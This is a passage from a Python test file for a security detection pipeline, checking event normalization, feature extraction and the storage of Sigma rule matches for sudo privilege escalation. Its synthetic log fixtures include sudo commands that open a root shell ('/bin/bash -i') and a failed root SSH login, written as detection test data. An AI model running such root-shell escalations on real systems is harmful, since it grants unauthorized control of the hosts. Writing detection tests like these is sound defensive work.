        _normalize("suricata", json.dumps({"timestamp": "2026-12-05T10:14:00Z", "event_type": "alert", "host": "s1", "src_ip": "198.51.100.1", "dest_ip": "10.0.0.5", "alert": {"severity": 2, "signature": "Test"}})),
        _normalize("windows_event_log", _winsec_xml(4648, {"SubjectUserName": "alice", "TargetUserName": "admin", "TargetServerName": "dc01"})),
        _normalize("auth", "2026-12-05T10:14:00Z host1 sshd[1]: Failed password for root from 198.51.100.10 port 2222 ssh2"),
        _normalize("auth", "2026-12-05T10:14:00Z host1 sudo[2]: alice : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh"),
    ]
    for sample in samples:
        snap = copy.deepcopy(sample)
        raw_feats = extractor.extract_features(sample)
        assert sample == snap
        validated = EventFeatures(**raw_feats)
        assert set(raw_feats.keys()) == {"categorical", "network", "process", "file", "dns", "temporal"}
        assert "behavioral" not in raw_feats
        assert "time_since_last_event_from_host" not in raw_feats["temporal"]
        assert validated.categorical.source == sample["source"]

    # 2. Verify DJ DetectionResultPipelineService persistence alignment (`rule_metadata` vs `explanation_data`)
    sudo_bad = _normalize(
        "auth",
        "2026-12-05T10:14:00Z app01 sudo[5001]: bob : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i",
    )
    norm_row = NormalizedEvent(
        id=1,
        event_id=sudo_bad["event_id"],
        raw_envelope_id=1,
        ingestion_id=sudo_bad["ingestion_id"],
        event_timestamp=sudo_bad["timestamp"],
        source_type="auth",
        sensor_id="sensor-day37-01",
        event_category=sudo_bad["event_category"],
        event_type=sudo_bad["event_type"],
        host=sudo_bad["host"],
        severity=sudo_bad["severity"],
        user_name=sudo_bad["user"],
        process=sudo_bad["process"],
        command_line=sudo_bad["command_line"],
        event_metadata=sudo_bad["metadata"],
        normalization_status="normalized",
    )

    async def _run_persistence_check() -> None:
        sess = InMemoryDetectionResultsSession()
        out = await pipeline_svc.process_normalized_event(sess, norm_row)
        assert out["status"] == "persisted"
        assert out["created"] == 1
        dto: DetectionResult = out["results"][0]
        rec = await get_detection_result_by_id(sess, dto.detection_id)
        assert rec is not None
        assert rec.detector_type == DetectorTypeEnum.RULE_SIGMA.value
        assert len(rec.detector_id) <= 128
        assert len(rec.detector_version) <= 64
        assert rec.severity == 4
        assert rec.confidence == 1.0
        assert rec.raw_score is None
        assert rec.mitre_techniques == ["T1548.003"]
        # Rule catalog metadata stored cleanly in `rule_metadata` JSONB
        assert rec.rule_metadata["rule_id"] == "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2004"
        assert rec.rule_metadata["title"].startswith("Linux Sudo")
        assert rec.rule_metadata["rule_hash"].startswith("sha256:")
        assert rec.rule_metadata["logsource"] == {"product": "linux", "service": "sudo"}
        assert "attack.t1548.003" in rec.rule_metadata["tags"]
        # Non-duplicative separation: match tree stays in explanation_data, rule catalog stays in rule_metadata
        assert "matched_fields" in (rec.explanation_data or {})
        assert "rule_hash" not in (rec.explanation_data or {})
        assert "logsource" not in (rec.explanation_data or {})
        assert "tags" not in (rec.explanation_data or {})
        # JSON round-trip & Day 28 DetectionCandidate bridge compatibility
        json.dumps(rec.rule_metadata)
        roundtrip_dto = to_detection_result_dto(rec)
        cand: DetectionCandidate = sigma_result_to_detection_candidate(
            roundtrip_dto, norm_row, rule_metadata=rec.rule_metadata
        )
        assert cand.rule_id == "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2004"
        assert cand.rule_name == rec.rule_metadata["title"]
        # Standalone helper also matches persisted metadata
        meta_obj = next(r.metadata for r in report.rules if r.metadata.rule_id == rec.detector_id)
        assert build_sigma_rule_metadata(meta_obj) == rec.rule_metadata

    asyncio.run(_run_persistence_check())


def test_http_and_kafka_ingestion_paths_do_not_auto_activate_sigma() -> None:
    sig_ingest = inspect.signature(IngestionService.ingest_envelope)
    assert sig_ingest.parameters["detection_hook"].default is None
    sig_kafka = inspect.signature(KafkaIngestionBridge.__init__)
    assert sig_kafka.parameters["detection_hook"].default is None
